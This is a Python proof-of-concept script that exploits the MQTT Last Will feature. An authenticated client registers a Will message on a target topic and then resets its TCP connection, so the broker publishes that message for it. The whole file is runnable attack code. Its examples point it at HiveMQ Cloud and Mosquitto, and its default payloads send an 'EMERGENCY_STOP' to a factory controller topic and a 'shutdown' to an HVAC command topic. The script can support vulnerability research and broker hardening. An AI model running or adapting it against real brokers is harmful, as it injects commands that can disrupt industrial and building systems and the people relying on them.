#!/usr/bin/env python3
"""
MQTT Will Message Injection via Abnormal Disconnect — Proof of Concept

Vulnerability:
  An authenticated MQTT client can inject arbitrary messages into any topic
  by registering a malicious Last Will and Testament (LWT) during CONNECT,
  then deliberately terminating the TCP connection without sending DISCONNECT.
  The broker publishes the Will message on the attacker's behalf.

  The attacker sends ZERO PUBLISH packets. The broker acts as a proxy publisher.

Tested on:
  - HiveMQ Cloud (Serverless Free Tier, eu1) — 2026-03-28
  - Eclipse Mosquitto 2.x (Docker) — 2026-03-27

Usage:
  # Against HiveMQ Cloud (TLS + username/password)
  python will_message_injection.py \\
    --host <endpoint>.s1.eu.hivemq.cloud --port 8883 \\
    --tls --username <user> --password <pass>

  # Against local Mosquitto (no auth, no TLS)
  python will_message_injection.py --host localhost --port 1883

  # Against local Mosquitto (with auth)
  python will_message_injection.py --host localhost --port 1883 \\
    --username admin --password secret

Requirements:
  pip install paho-mqtt
"""

import argparse
import json
import socket
import struct
import sys
import threading
import time
from datetime import datetime, timezone

try:
    import paho.mqtt.client as mqtt
    from paho.mqtt.enums import CallbackAPIVersion
    CBV1 = CallbackAPIVersion.VERSION1
except ImportError:
    print("[ERROR] paho-mqtt not installed. Run: pip install paho-mqtt")
    sys.exit(1)

SEP = "=" * 70
THIN = "-" * 70


def ts():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%fZ")


def log(msg):
    print(f"  [{ts()}] {msg}")


def banner(title):
    print(f"\n{SEP}\n  {title}\n{SEP}")


def make_client(args, client_id, protocol=mqtt.MQTTv311):
    c = mqtt.Client(CBV1, client_id=client_id,
                    protocol=protocol, clean_session=True)
    if args.tls:
        c.tls_set()
    if args.username:
        c.username_pw_set(args.username, args.password)
    return c


def test_will_injection(args):
    """
    Core PoC: Will message injection via abnormal disconnect.

    Attack flow:
      1. Victim subscribes to target topic
      2. Attacker CONNECTs with Will = {target_topic, malicious_payload}
      3. Attacker kills TCP socket (no DISCONNECT)
      4. Broker detects keepalive timeout → publishes Will to victim
    """
    will_topic = args.topic
    will_payload = args.payload

    banner("MQTT Will Message Injection PoC")
    log(f"Target broker: {args.host}:{args.port}")
    log(f"TLS: {args.tls}")
    log(f"Auth: {'yes' if args.username else 'none'}")
    log(f"Will Topic:   {will_topic}")
    log(f"Will Payload: {will_payload}")

    # ── Step 1: Victim subscribes ──
    print(f"\n{THIN}")
    log("STEP 1: Victim connects and subscribes to target topic")
    print(THIN)

    received_messages = []
    receive_event = threading.Event()

    def on_victim_connect(client, userdata, flags, rc, *extra):
        log(f"Victim CONNACK: rc={rc}")

    def on_victim_message(client, userdata, msg):
        receive_time = ts()
        received_messages.append({
            "time": receive_time,
            "topic": msg.topic,
            "payload": msg.payload.decode("utf-8", errors="replace"),
            "qos": msg.qos,
            "retain": msg.retain,
        })
        log(f"Victim RECEIVED message on '{msg.topic}'")
        receive_event.set()

    victim = make_client(args, "victim-plc-controller-01")
    victim.on_connect = on_victim_connect
    victim.on_message = on_victim_message
    victim.connect(args.host, args.port)
    victim.subscribe(will_topic, qos=1)
    victim.loop_start()
    time.sleep(1.5)
    log(f"Victim subscribed to '{will_topic}' (QoS 1)")

    # ── Step 2: Attacker connects with malicious Will ──
    print(f"\n{THIN}")
    log("STEP 2: Attacker connects with malicious Will message")
    print(THIN)

    keepalive = 5
    attacker = make_client(args, "attacker-rogue-device-01")
    attacker.will_set(will_topic, will_payload, qos=1, retain=False)

    attacker_connected = threading.Event()

    def on_attacker_connect(client, userdata, flags, rc, *extra):
        log(f"Attacker CONNACK: rc={rc}")
        attacker_connected.set()

    attacker.on_connect = on_attacker_connect
    attacker.connect(args.host, args.port, keepalive=keepalive)
    attacker.loop_start()
    attacker_connected.wait(timeout=5)

    log(f"Attacker connected (keepalive={keepalive}s)")
    log(f"Will registered: topic='{will_topic}', payload='{will_payload}'")
    log(f"Attacker has sent 0 PUBLISH packets")

    # ── Step 3: Abnormal disconnect ──
    print(f"\n{THIN}")
    log("STEP 3: Attacker terminates TCP without DISCONNECT")
    print(THIN)

    disconnect_time = ts()
    try:
        raw_sock = getattr(attacker._sock, '_sock', attacker._sock)
        raw_sock.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER,
                            struct.pack('ii', 1, 0))
        attacker._sock.close()
    except Exception:
        try:
            attacker._sock.close()
        except Exception:
            pass
    attacker.loop_stop()

    log(f"TCP RST sent at {disconnect_time}")
    log(f"No DISCONNECT packet was sent (this is the attack trigger)")
    log(f"Attacker is now offline. Total PUBLISH packets sent: 0")

    # ── Step 4: Wait for Will delivery ──
    print(f"\n{THIN}")
    log("STEP 4: Waiting for broker to detect timeout and publish Will")
    print(THIN)

    expected_delay = keepalive * 1.5
    log(f"Expected broker detection: ~{expected_delay:.1f}s (1.5x keepalive)")
    log("Waiting...")

    delivered = receive_event.wait(timeout=max(expected_delay * 3, 20))

    victim.loop_stop()
    victim.disconnect()

    # ── Results ──
    banner("RESULTS")

    if delivered and len(received_messages) > 0:
        msg = received_messages[0]
        log(f"Will message DELIVERED to victim:")
        log(f"  Time:    {msg['time']}")
        log(f"  Topic:   {msg['topic']}")
        log(f"  Payload: {msg['payload']}")
        log(f"  QoS:     {msg['qos']}")
        log(f"  Retain:  {msg['retain']}")
        log("")

        if msg["topic"] == will_topic and msg["payload"] == will_payload:
            log("[VULNERABILITY CONFIRMED]")
            log("")
            log("The broker published the attacker's Will message to the")
            log(f"target topic '{will_topic}' after detecting the abnormal")
            log("disconnect. The attacker sent ZERO PUBLISH packets.")
            log("The broker acted as a proxy publisher for the attacker.")

            print(f"\n{THIN}")
            log("ATTACK SUMMARY")
            print(THIN)
            log(f"Broker:             {args.host}:{args.port}")
            log(f"Attacker packets:   1 (CONNECT only)")
            log(f"PUBLISH packets:    0 (broker published on attacker's behalf)")
            log(f"Will Topic:         {will_topic}")
            log(f"Will Payload:       {will_payload}")
            log(f"Victim received:    YES")
            log(f"Disconnect time:    {disconnect_time}")
            log(f"Delivery time:      {msg['time']}")

            return True
        else:
            log("[UNEXPECTED] Message content mismatch")
            return False
    else:
        log("[NOT VULNERABLE] No Will message received within timeout")
        log("The broker may have suppressed the Will or does not support LWT.")
        return False


def main():
    parser = argparse.ArgumentParser(
        description="MQTT Will Message Injection PoC",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # HiveMQ Cloud
  python will_message_injection.py \\
    --host abc123.s1.eu.hivemq.cloud --port 8883 \\
    --tls --username myuser --password mypass

  # Local Mosquitto (no auth)
  python will_message_injection.py --host localhost --port 1883

  # Custom topic and payload
  python will_message_injection.py --host localhost --port 1883 \\
    --topic "building/hvac/cmd" --payload '{"action":"shutdown"}'
""")

    parser.add_argument("--host", required=True, help="Broker hostname")
    parser.add_argument("--port", type=int, default=1883, help="Broker port (default: 1883)")
    parser.add_argument("--tls", action="store_true", help="Enable TLS (required for cloud brokers)")
    parser.add_argument("--username", default=None, help="MQTT username")
    parser.add_argument("--password", default=None, help="MQTT password")
    parser.add_argument("--topic", default="factory/line1/controller1/cmd",
                        help="Target Will topic (default: factory/line1/controller1/cmd)")
    parser.add_argument("--payload", default="EMERGENCY_STOP",
                        help="Malicious Will payload (default: EMERGENCY_STOP)")

    args = parser.parse_args()

    success = test_will_injection(args)

    print(f"\n{SEP}")
    if success:
        print("  EXIT: VULNERABILITY CONFIRMED")
    else:
        print("  EXIT: NOT VULNERABLE (or test failed)")
    print(SEP)

    return 0 if success else 1


if __name__ == "__main__":
    sys.exit(main())
